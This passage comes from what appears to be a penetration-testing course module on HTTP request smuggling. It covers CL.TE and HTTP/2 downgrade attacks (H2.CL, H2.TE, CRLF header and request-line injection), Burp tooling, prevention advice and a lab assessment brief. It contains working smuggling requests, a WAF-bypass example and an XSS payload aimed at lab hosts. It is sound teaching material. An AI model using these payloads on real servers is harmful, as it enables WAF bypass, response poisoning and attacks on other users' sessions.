Vuln: "><script>alert(1)</script>
Dummy: 
```

If the subsequent request that hits the web server is our victim's request, we successfully altered the request in such a way that it now contains the payload in the `Vuln` header from the web server's perspective. Thus, the response the victim receives contains the XSS payload, and we have successfully exploited our victim.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Request smuggling detection and exploitation corrupts real requests that hit the vulnerable application and may affect real users. As such, we need to apply proper care during real engagements to avoid putting real application users at risk.</p>
    </div>
</div>


# Request Smuggling Tools & Prevention

---

After discussing different types of HTTP request smuggling vulnerabilities, let's examine the tools available to help identify and exploit these types of attacks. Lastly, we will discuss how to protect ourselves against HTTP request smuggling vulnerabilities.

---

## Tools of the Trade

A valuable tool for identifying and exploiting HTTP request smuggling vulnerabilities is the Burp Extension [HTTP Request Smuggler](https://github.com/PortSwigger/http-request-smuggler). We can install it from the Burp Extensions Store in the `Extensions` tab. Go to `BApp Store` and install the extension from there.

The first convenient functionality provided by the extension is the conversion of request bodies to chunked encoding. Since chunked encoding specifies the size of each chunk in hexadecimal format, we need to convert the length for each chunk from decimal to hexadecimal. The HTTP Request Smuggler extension can do this for us. To do so, send an arbitrary POST request to Burp repeater, for instance, the following:

```http
POST / HTTP/1.1
Host: clte.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 17

param1=HelloWorld
```

We can then right-click the request and go to `Extensions > HTTP Request Smuggler > Convert to chunked`:

![HTTP request and response. Request: POST to / on clte.htb with parameter param1=HelloWorld. Content-Type: application/x-www-form-urlencoded. Extensions menu open, showing "HTTP Request Smuggler" with option "Convert to chunked" selected.](images/module-191-034.png)

This will automatically convert the request to the chunked format for us:

```http
POST / HTTP/1.1
Host: clte.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 28
Transfer-Encoding: chunked

11
param1=HelloWorld
0


```

Additionally, we can use the extension to exploit request smuggling vulnerabilities. As an example, let's consider a setup that is vulnerable to a `CL.TE` attack. We can exploit this using the extension by right-clicking our request formatted in chunked encoding and selecting `Extensions > HTTP Request Smuggler > Smuggle attack (CL.TE)`:

![HTTP request and response. Request: POST to / on clte.htb with parameter param1=HelloWorld. Transfer-Encoding: chunked. Extensions menu open, showing "HTTP Request Smuggler" with options "Smuggle attack (CL.TE)" and "Smuggle attack (TE.CL)". Response: 200 OK. Headers include Server: ATS/7.1.1, Connection: keep-alive, Content-Type: text/html. HTML document begins.](images/module-191-038.png)

This will open a `Turbo Intruder` window for us. We can change the prefix in the attack script to customize the exploit. For a simple proof of concept, let's change the prefix to a GET request to `/admin.php` like so:

![Turbo Intruder interface showing a POST request with parameter param1=HelloWorld and chunked encoding. Script section includes a prefix for a GET request to /admin.php.](images/module-191-037.png)

Click on the `Attack` button at the bottom of the Turbo Intruder window. Turbo Intruder will now periodically exploit the target once every second. After a few seconds, we can click on `Halt` to stop the attack and analyze the requests to determine whether the target is vulnerable.

The first request sent in each iteration is the crafted request that contains the smuggled request to `/admin.php` in its body:

![Turbo Intruder interface showing multiple requests. Request: POST to / on clte.htb with parameter param1=HelloWorld and chunked encoding. Includes a prefixed GET request to /admin.php. Response: 200 OK. Headers include Server: ATS/7.1.1, Connection: keep-alive, Content-Type: text/html. HTML document begins.](images/module-191-036.png)

While the remaining requests in each iteration do not contain the payload. They simulate the victim's request and are sent to trigger the vulnerability:

![Turbo Intruder interface showing multiple requests. Request: POST to / on clte.htb with parameter param1=HelloWorld and chunked encoding. Response: 200 OK. Headers include Server: ATS/7.1.1, Connection: keep-alive, Content-Type: text/html. HTML document begins.](images/module-191-035.png)

When examining the response length in the table in the upper half of the two screenshots, we can see that the second request has a different response length. From this, we can conclude that the request smuggling vulnerability was successful. While the first request (and all other requests except the second one) have a response length of `4618` as the web server responds with the web application's index, the second response contains `/admin.php`, which is the response to our smuggled request. We can therefore conclude that the second request triggered the smuggled request. Thus, the setup is vulnerable to a `CL.TE` request smuggling vulnerability.

We could also adjust the exploit script to more specifically fit our needs by adding or removing victim requests, adding parameters to the smuggled request, or changing the sleep timer between iterations. Additionally, the HTTP request smuggler extension can be used in the same way to exploit `TE.CL` vulnerabilities.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> To become familiar with the tool, feel free to try it on the previous request smuggling labs.</p>
    </div>
</div>

---

## HTTP Request Smuggling Prevention

Preventing HTTP request smuggling attacks is generally no easy task, as the issues causing request smuggling vulnerabilities often reside within the web server software itself. Thus, it cannot be prevented from within the web application. Furthermore, web application developers may be unaware of underlying quirks in the web server that can lead to HTTP request smuggling vulnerabilities, leaving them unable to prevent them. However, there are some general recommendations we can follow when configuring our deployment setup to ensure that the risk of HTTP request smuggling vulnerabilities is as minimal as possible, or at least the impact is reduced:

- Ensure that the web server and reverse proxy software are kept up-to-date, such that patches for security issues are installed as soon as possible
- Ensure that client-side vulnerabilities that might seem unexploitable on their own, such as self-XSS vulnerabilities, are still patched, as they might become exploitable in an HTTP request smuggling scenario
- Ensure that the default behavior of the web server is to close TCP connections if any exception or error occurs on the web server level during request handling or request parsing
- If possible, configure HTTP/2 usage between the client and web server and ensure that lower HTTP versions are disabled. We will discuss in the upcoming sections why this is beneficial


# Introduction to HTTP/2

---

[HTTP/2](https://datatracker.ietf.org/doc/html/rfc9113) is the version of the HTTP standard that most traffic uses today, designed to reduce latency and enhance the performance of HTTP traffic. Additionally, the new version also comes with improved security, particularly regarding request smuggling. However, as we will see in this section, if HTTP/2 is misused in a deployment setting, request smuggling vulnerabilities can still arise.

---

## What is HTTP/2?

HTTP/2 was introduced in 2015 and implements improvements to HTTP traffic while maintaining HTTP semantics. In particular, HTTP methods, HTTP headers, and HTTP query paths still exist; however, the data is formatted differently during transit. Specifically, this means that there is no noticeable difference in a web proxy like Burp, since HTTP/2 requests and responses are displayed in the same way we are accustomed to with HTTP/1.1. However, data is formatted differently during actual transmission to allow for performance improvements. While HTTP/1.1 is a string-based protocol, meaning HTTP requests and responses are sent as strings, as we can see in Burp, HTTP/2 is a binary protocol. Just like TCP, data is not sent in a string format but in a lower-level binary format that is not human-readable.

Let's examine example HTTP/1.1 and HTTP/2 requests and compare them, starting with an HTTP/1.1 request:

```http
GET /index.php HTTP/1.1
Host: http2.htb


```

In HTTP/2, the same request is represented using so-called `pseudo-headers`:

<pre><code><span style="color:red">:method</span> <span style="color:green">GET</span>
<span style="color:red">:path</span> <span style="color:green">/index.php</span>
<span style="color:red">:authority</span> <span style="color:green">http2.htb</span>
<span style="color:red">:scheme</span> <span style="color:green">https</span>
</code></pre>

The following pseudo-headers are defined in an HTTP/2 request. Have a look at section 8.3.1 of the RFC [here](https://datatracker.ietf.org/doc/html/rfc9113#name-request-pseudo-header-field) for more details:

- `:method`: the HTTP method
- `:scheme`: the protocol scheme (typically `http` or `https`)
- `:authority`: similar to the HTTP `Host` header
- `:path`: the requested path including the query string

Burp displays requests in the HTTP/1.1 format. However, in Burp Repeater, we can see the HTTP/2 pseudo-headers in the Burp Inspector:

![HTTP/2 GET request to /index.php on http2.htb. User-Agent: Mozilla/5.0. Inspector shows headers: scheme (https), method (GET), path (/index.php), authority (http2.htb), user-agent.](images/module-191-039.png)

Another critical change regarding security, particularly regarding request smuggling, is that the `chunked` encoding is no longer supported in HTTP/2. Additionally, since HTTP/2 transmits the request body as binary data frames, an explicit length field is not required to determine its length. The data frames contain a built-in length field that any system can use to calculate the length of the request body. Thus, request smuggling attacks are almost impossible when HTTP/2 is used end-to-end in a deployment.


# HTTP/2 Downgrading

---

HTTP/2 downgrading occurs when HTTP clients communicate with the reverse proxy over HTTP/2, while the reverse proxy and web server communicate over HTTP/1.1. In this scenario, the reverse proxy needs to rewrite all incoming HTTP/2 requests to HTTP/1.1. Additionally, all incoming HTTP/1.1 responses from the web server must be rewritten to HTTP/2. This behavior leaves the door open for request smuggling vulnerabilities.

![Diagram of a reverse proxy setup. User connects via HTTP/2 to a reverse proxy, which forwards requests to a web server using HTTP/1.1.](images/module-191-040.png)

While it may seem unclear why such a setting would ever be used in a real-world deployment, there can be several reasons for it. Perhaps it's a misconfiguration on the system administrator's part. Maybe it's the reverse proxy's default behavior that the system administrator is unaware of. Regardless of the reason, such deployments exist in the real world and can enable request smuggling attacks even when the supposedly secure HTTP/2 is used.

---

## Downgrading leading to Request Smuggling

#### Foundation

Before diving into an example, let's explore how rewriting HTTP/2 requests to HTTP/1.1 can lead to request smuggling vulnerabilities. As mentioned previously, HTTP/2 provides a built-in mechanism to determine the length of a request body, making the CL header obsolete. However, it says in the [HTTP/2 RFC](https://datatracker.ietf.org/doc/html/rfc9113):

```txt
A request or response that includes a payload body can include a content-length header field. A request or response is also malformed if the value of a content-length header field does not equal the sum of the DATA frame payload lengths that form the body.
```

Thus, the CL header is explicitly allowed, provided it is correct. However, if the reverse proxy fails to validate the provided CL header and instead rewrites the request to HTTP/1.1 using the faulty CL header, request smuggling vulnerabilities arise. This results in a so-called `H2.CL` vulnerability. Assuming an attacker sends the following HTTP/2 request (header names are <code><span style="color:red">red</span></code>, header values are <code><span style="color:green">green</span></code>, and the request body is <code><span style="color:yellow">yellow</span></code>):

<pre><code><span style="color:red">:method</span> <span style="color:green">POST
</span>
<span style="color:red">:path</span> <span style="color:green">/
</span>
<span style="color:red">:authority</span> <span style="color:green">http2.htb
</span>
<span style="color:red">:scheme</span> <span style="color:green">http
</span>
<span style="color:red">content-length</span> <span style="color:green">0
</span>
<span style="color:yellow">GET /smuggled HTTP/1.1
Host: http2.htb

</span>
</code></pre>

The vulnerable reverse proxy trusts the provided CL header and thus uses it when rewriting the request to HTTP/1.1, resulting in the following TCP stream:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: http2.htb
Content-Length: 0


</span><span style="color:green">GET /smuggled HTTP/1.1
Host: http2.htb


</span></code></pre>

After the HTTP/1.1 rewriting, the TCP stream contains two requests due to the manipulated CL header: a POST request to `/` and a GET request to `/smuggled`. However, the reverse proxy only ever sees a POST request to `/` with the other request being contained within that request's body. Since the web server receives the rewritten HTTP/1.1 TCP stream from the reverse proxy, it sees two requests, meaning we have successfully smuggled the second request past the reverse proxy. 

Similarly, we can create an `H2.TE` vulnerability with the TE header. The [HTTP/2 RFC](https://datatracker.ietf.org/doc/html/rfc9113) says:

```txt
HTTP/2 uses DATA frames to carry message content. The chunked transfer encoding defined in Section 7.1 of [HTTP/1.1] cannot be used in HTTP/2; see Section 8.2.2.
```

If a reverse proxy accepts HTTP/2 requests containing the TE header and uses it when rewriting the request to HTTP/1.1, we can achieve request smuggling with an HTTP/2 request similar to the following (header names are <code><span style="color:red">red</span></code>, header values are <code><span style="color:green">green</span></code>, and the request body is <code><span style="color:yellow">yellow</span></code>):

<pre><code><span style="color:red">:method</span> <span style="color:green">POST
</span>
<span style="color:red">:path</span> <span style="color:green">/
</span>
<span style="color:red">:authority</span> <span style="color:green">http2.htb
</span>
<span style="color:red">:scheme</span> <span style="color:green">http
</span>
<span style="color:red">transfer-encoding</span> <span style="color:green">chunked
</span>
<span style="color:yellow">0

GET /smuggled HTTP/1.1
Host: http2.htb

</span>
</code></pre>

A vulnerable reverse proxy creates the following TCP stream:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: http2.htb
Transfer-Encoding: chunked
Content-Length: 48

0

</span><span style="color:green">GET /smuggled HTTP/1.1
Host: http2.htb


</span></code></pre>

The reverse proxy adds the CL header during the rewriting process to inform the web server about the request body's length. However, because the TE header takes precedence over the CL header in HTTP/1.1, the web server treats the first request as chunked-encoded. The empty chunk terminates the first request, causing the smuggled data to be treated as a separate request. Thus, from the web server's perspective, the TCP stream contains two separate requests, whereas the reverse proxy sees only a single POST request. Therefore, we successfully smuggled the second request past the reverse proxy. 

#### H2.CL Example

As a practical example, consider the following scenario. We have a simple website that runs behind a reverse proxy that also implements a WAF. We want to access the flag by revealing it:

![Text indicating a flag has not been revealed. Button labeled "Reveal Flag."](images/module-191-041.png)

The flag can be revealed by sending a request with the GET parameter `reveal_flag=1`. However, the WAF blocks all requests that contain this GET parameter. To bypass the WAF, we can utilize an `H2.CL` vulnerability. By applying what we discussed above, we know we need to smuggle the request that reveals the flag to hide it from the WAF, while ensuring the web server still parses it correctly. For that, we can set the CL header to `0` just like in the example above and use a request like the following (make sure to uncheck the `Update Content-Length` option in Burp Repeater):

```http
POST /index.php HTTP/2
Host: http2.htb
Content-Length: 0

POST /index.php?reveal_flag=1 HTTP/1.1
Host: http2.htb


```

Due to the behavior explained above, this will bypass the WAF and reveal the flag for us. When we need to obtain a response to our smuggled request, we can use tab groups in Burp and send multiple requests sequentially over the same TCP connection, as demonstrated in previous sections. For instance, the first request, which contains the smuggled request, could look like this:

```http
POST /index.php HTTP/2
Host: http2.htb
Content-Length: 0

POST /index.php?reveal_flag=1 HTTP/1.1
Foo: 
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Remember to ensure a correct syntax of the smuggled request by hiding the first request line of the second request in a dummy header. Keep in mind that the mandatory <code>Host</code> header will be appended by the follow-up request.</p>
    </div>
</div>


# Further H2 Vulnerabilities

---

While the H2.CL and H2.TE vulnerabilities we have discussed in the previous section are straightforward exploits, there are more complex H2 vulnerabilities. In many cases, the reverse proxy's request rewriting is not vulnerable simply when the CL or TE headers are present. However, we can exploit differences in HTTP/1.1 and HTTP/2 to trick the reverse proxy into rewriting the request in a way that causes desynchronization. In this section, we will explore these more complex cases that can lead to request smuggling vulnerabilities in HTTP/2 downgrading settings.

---

## Foundation

Since HTTP/2 is a binary protocol, there are inherent differences in the way data is represented in HTTP/1.1 and HTTP/2 requests. These differences in data representation lead to different behavior when it comes to certain control characters. In particular, HTTP headers in HTTP/1.1 cannot contain the CRLF control sequence `\r\n` because it is used to terminate a header. If it were included in a header value, it would just terminate the header. However, in HTTP/2, the headers are represented completely differently, allowing arbitrary characters to be contained in the headers, at least in theory. In practice, the HTTP/2 RFC defines the following restrictions in section [8.2.1](https://datatracker.ietf.org/doc/html/rfc9113#section-8.2.1):

```txt
Failure to validate fields can be exploited for request smuggling attacks. 
In particular, unvalidated fields might enable attacks when messages are forwarded using HTTP/1.1, 
where characters such as carriage return (CR), line feed (LF), and COLON are used as delimiters. 
Implementations MUST perform the following minimal validation of field names and values:

- A field name MUST NOT contain characters in the ranges 0x00-0x20, 0x41-0x5a, or 0x7f-0xff (all ranges inclusive). This specifically excludes all non-visible ASCII characters, ASCII SP (0x20), and uppercase characters ('A' to 'Z', ASCII 0x41 to 0x5a).

- With the exception of pseudo-header fields, which have a name that starts with a single colon, field names MUST NOT include a colon (ASCII COLON, 0x3a).

- A field value MUST NOT contain the zero value (ASCII NUL, 0x00), line feed (ASCII LF, 0x0a), or carriage return (ASCII CR, 0x0d) at any position.

- A field value MUST NOT start or end with an ASCII whitespace character (ASCII SP or HTAB, 0x20 or 0x09).

<SNIP>

A request or response that contains a field that violates any of these conditions MUST be treated as malformed. 
In particular, an intermediary that does not process fields when forwarding messages MUST NOT 
forward fields that contain any of the values that are listed as prohibited above.
```

In particular, according to the standard, implementations should reject requests containing special characters, such as CR, LF, and `:` in HTTP headers. If a reverse proxy does not implement this correctly or skips it entirely, we might be able to exploit request smuggling by creating an `H2.TE` vulnerability. Let's discuss a few examples of this.


---

## Request Header Injection

If the reverse proxy does not check for CRLF characters in HTTP/2 header `values` before rewriting the request to HTTP/1.1, we might be able to create a request smuggling vulnerability with an HTTP/2 request like the following (header names are <code><span style="color:red">red</span></code>, header values are <code><span style="color:green">green</span></code>, and the request body is <code><span style="color:yellow">yellow</span></code>):

<pre><code><span style="color:red">:method</span> <span style="color:green">POST
</span>
<span style="color:red">:path</span> <span style="color:green">/
</span>
<span style="color:red">:authority</span> <span style="color:green">http2.htb
</span>
<span style="color:red">:scheme</span> <span style="color:green">http
</span>
<span style="color:red">dummy</span> <span style="color:green">asd\r\nTransfer-Encoding: chunked
</span>
<span style="color:yellow">0

GET /smuggled HTTP/1.1
Host: http2.htb

</span>
</code></pre>

The HTTP/2 request contains a header `dummy` with the value `asd\r\nTransfer-Encoding: chunked` since the CRLF sequence has no special meaning in HTTP/2. A vulnerable reverse proxy creates the following TCP stream:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: http2.htb
Dummy: asd
Transfer-Encoding: chunked
Content-Length: 48

0

</span><span style="color:green">GET /smuggled HTTP/1.1
Host: http2.htb


</span></code></pre>

When rewriting the request to HTTP/1.1, the semantics of the CRLF sequence change as it now separates headers from each other. Therefore, the HTTP/1.1 request now contains a header `Dummy` with the value `asd`, and a header `Transfer-Encoding` with the value `chunked`. Furthermore, the reverse proxy adds the CL header during rewriting to inform the web server of the request body length. However, since the TE header has precedence over the CL header, the web server treats the first request as having chunked encoding. Thus, we have an `H2.TE` vulnerability.

---

## Header Name Injection

A similar issue arises if the reverse proxy does not properly verify the HTTP/2 header `names` before rewriting the request to HTTP/1.1. We might be able to create a request smuggling vulnerability with an HTTP/2 request like the following (header names are <code><span style="color:red">red</span></code>, header values are <code><span style="color:green">green</span></code>, and the request body is <code><span style="color:yellow">yellow</span></code>):

<pre><code><span style="color:red">:method</span> <span style="color:green">POST
</span>
<span style="color:red">:path</span> <span style="color:green">/
</span>
<span style="color:red">:authority</span> <span style="color:green">http2.htb
</span>
<span style="color:red">:scheme</span> <span style="color:green">http
</span>
<span style="color:red">dummy: asd\r\nTransfer-Encoding</span> <span style="color:green">chunked
</span>
<span style="color:yellow">0

GET /smuggled HTTP/1.1
Host: http2.htb

</span>
</code></pre>

The HTTP/2 request contains a header `dummy: asd\r\nTransfer-Encoding` with the value `chunked` since the CRLF sequence has no special meaning in HTTP/2. A vulnerable reverse proxy creates the following TCP stream:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: http2.htb
Dummy: asd
Transfer-Encoding: chunked
Content-Length: 48

0

</span><span style="color:green">GET /smuggled HTTP/1.1
Host: http2.htb


</span></code></pre>

When rewriting the request to HTTP/1.1, the semantics of the CRLF sequence change as it now separates headers from each other. Therefore, the HTTP/1.1 request now contains a header `Dummy` with the value `asd`, and a header `Transfer-Encoding` with the value `chunked`. Just like in the previous case, we have an `H2.TE` vulnerability since the TE header has precedence over the CL header in HTTP/1.1.

---

## Request Line Injection

Since pseudo-headers are special in HTTP/2, they might be treated differently. It might therefore be worth checking them separately, since potential validation checks may not be applied. For instance, we can achieve request smuggling if the reverse proxy does not properly check the HTTP/2 pseudo-headers before rewriting the request to HTTP/1.1 with an HTTP/2 request like the following (header names are <code><span style="color:red">red</span></code>, header values are <code><span style="color:green">green</span></code>, and the request body is <code><span style="color:yellow">yellow</span></code>):

<pre><code><span style="color:red">:method</span> <span style="color:green">POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\nDummy: asd
</span>
<span style="color:red">:path</span> <span style="color:green">/
</span>
<span style="color:red">:authority</span> <span style="color:green">http2.htb
</span>
<span style="color:red">:scheme</span> <span style="color:green">http
</span>
<span style="color:yellow">0

GET /smuggled HTTP/1.1
Host: http2.htb

</span>
</code></pre>

The HTTP/2 request contains the value `POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\nDummy: asd` in the pseudo-header `:method`. A vulnerable reverse proxy creates the following TCP stream:

<pre><code><span style="color:red">POST / HTTP/1.1
Transfer-Encoding: chunked
Dummy: asd / HTTP/1.1
Host: http2.htb
Content-Length: 48

0

</span><span style="color:green">GET /smuggled HTTP/1.1
Host: http2.htb


</span></code></pre>

When rewriting the request to HTTP/1.1, the CRLF sequence in the method pseudo-header causes the TE header to be added to the request. The actual path and `HTTP/1.1` keyword are appended to the `Dummy` HTTP header during the rewriting process. Therefore, the HTTP/1.1 request now contains a header `Dummy` with the value `asd / HTTP/1.1`, and a header `Transfer-Encoding` with the value `chunked`. Just like in the previous cases, we have an `H2.TE` vulnerability since the TE header has precedence over the CL header in HTTP/1.1.


# HTTP/2 Downgrading Tools & Prevention

---

After discussing how to exploit HTTP request smuggling vulnerabilities in HTTP/2 settings, let's explore tools that can assist us during identification and exploitation. Lastly, we will discuss how to protect against HTTP/2 request smuggling vulnerabilities.

---

## Tools of the Trade

We can again use the Burp Extension [HTTP Request Smuggler](https://github.com/PortSwigger/http-request-smuggler) to make our lives significantly easier when hunting for HTTP/2-related request smuggling vulnerabilities.

To start, we can send any HTTP/2 request to Burp Repeater. As an example, consider the following request:

```http
GET /index.php?param1=HelloWorld HTTP/2
Host: http2.htb


```

We can then right-click the request and go to `Extensions > HTTP Request Smuggler > CL.0`:

![HTTP/2 GET request to /index.php with parameter param1=HelloWorld on http2.htb. Extensions menu open, showing "HTTP Request Smuggler" with options like "Header removal" and "CL.0".](images/module-191-042.png)

This will open a new window that is most likely too large for your screen. Just leave everything in the default settings and press `Enter` to start the scan. Burp will then run a scan for a `CL.0` vulnerability in the background, which is another type of request smuggling vulnerability. It is called `CL.0` vulnerability since the CL header is set to 0, and the request body contains only the smuggled request.

We can view the scan results in `Extensions > Installed`. When selecting the `HTTP Request Smuggler` extension from the list, select the `Output` Tab at the bottom of the window. The result is printed to the UI and looks like this:

```txt
Queueing reuest scan: CL.0
Found issue: CL.0 desync: h2CL|TRACE /
Target: https://172.17.0.2
HTTP Request Smuggler repeatedly issued the attached request. After 1 attempts, it got a response that appears to have been poisoned by the body of the previous request. For further details and information on remediation, please refer to https://portswigger.net/research/browser-powered-desync-attacks
Evidence: 
======================================
GET /index.php HTTP/2
Host: 172.17.0.2:8443
Origin: https://wguglsurkz2.com


======================================
POST /index.php HTTP/1.1
Host: 172.17.0.2:8443
Origin: https://wguglsurkz2.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

TRACE / HTTP/1.1
X-YzBqv: 
======================================
POST /index.php HTTP/1.1
Host: 172.17.0.2:8443
Origin: https://wguglsurkz2.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

TRACE / HTTP/1.1
X-YzBqv: 
======================================
```

Burp tells us that the web application is vulnerable to a `CL.0` vulnerability. It gives us a proof-of-concept request to verify the finding from the automated scan. Let's verify the result. To do so, we will use the following requests from the above output. Request 1:

```http
POST /index.php HTTP/2
Host: 172.17.0.2:8443
Origin: https://wguglsurkz2.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

TRACE / HTTP/1.1
X-YzBqv: 
```

Request 2:

```http
GET /index.php HTTP/2
Host: 172.17.0.2:8443
Origin: https://wguglsurkz2.com


```

Create a tab group in Burp Repeater and ensure that the `Update Content-Length` option is unchecked for the first request. To verify that other users can be affected, we will send the two requests subsequently via separate TCP connections using the `Send group in sequence (separate connections)` option. This results in the following two responses. The first response is a `200` status code and contains the index we requested:

![HTTP/2 POST request to /index.php on 172.17.0.2:8443 with Content-Length: 0. Includes a TRACE request. Response: 200 OK. Headers include Server: Apache/2.4.41, Content-Type: text/html, Via: HTTP/2.0 Armeria proxy.](images/module-191-044.png)

However, the second response is a `405` status code:

![HTTP/2 GET request to /index.php on 172.17.0.2:8443 with Origin header. Response: 405 Method Not Allowed. Headers include Server: Apache/2.4.41, Content-Type: text/html, Via: HTTP/2.0 Armeria proxy.](images/module-191-043.png)

This indicates that we successfully smuggled the `TRACE` request past the reverse proxy and influenced the second request, demonstrating a request smuggling vulnerability using the Burp extension `HTTP Request Smuggler`.

---

## HTTP/2 Attacks Prevention

The leading cause of the attacks described here is `HTTP/2 downgrading`. Reverse proxies should not rewrite HTTP/2 requests to HTTP/1.1. Instead, HTTP/2 should be implemented end-to-end such that no rewriting is required. The difference between the two protocol versions means that minor deviations from the specifications in the implementation of reverse proxy and web server software can lead to vulnerabilities, such as request smuggling. Proper configuration and implementation of HTTP/2 prevent these issues entirely.


# Skills Assessment

---

The tech company `SentinelFrame Solutions` has commissioned an external penetration test of its primary web application after recently deploying a WAF and relocating its administrative interface from the standard `/admin` endpoint to a concealed path for additional security. While confident that these measures strengthen their defensive posture, the company wants assurance that no hidden misconfigurations, logic flaws, or overlooked weaknesses remain in the application's overall design. Your objective is to evaluate whether the WAF's protections and the obscured admin route truly provide meaningful security or if underlying vulnerabilities could still allow unauthorized access or data exposure. Try to utilize the various techniques you learned in this module to identify and exploit vulnerabilities found in the web application.

The customer has set up an email account for you, which you can access at the endpoint `/mail` to enable testing of the entire web application. Your email address is `attacker@evil.htb`.


